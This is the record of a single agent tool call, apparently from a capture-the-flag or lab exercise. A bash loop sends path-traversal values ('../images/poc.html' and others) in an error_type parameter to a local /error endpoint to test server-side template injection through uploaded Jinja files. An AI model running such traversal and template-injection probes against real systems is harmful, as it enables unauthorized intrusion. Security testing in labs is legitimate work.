# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 ../images/ 相对路径包含上传的 Jinja 模板文件，验证 SSTI 求值","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 for t in '../images/poc.html' '../images/pp.html' '../images/tplpoc.html'; do echo \"===== error_type=$t\"; curl -s -o /tmp/o6.html -w 'HTTP %{http_code} len=%{size_download}\\n' -b cj.txt --get --data-urlencode \"error_type=$t\" --data-urlencode 'error_message=x' 'http://127.0.0.1:32931/error'; sed -n '25,34p' /tmp/o6.html; done","timeout":40},"identifier":"ssti_via_relative_images"}
```

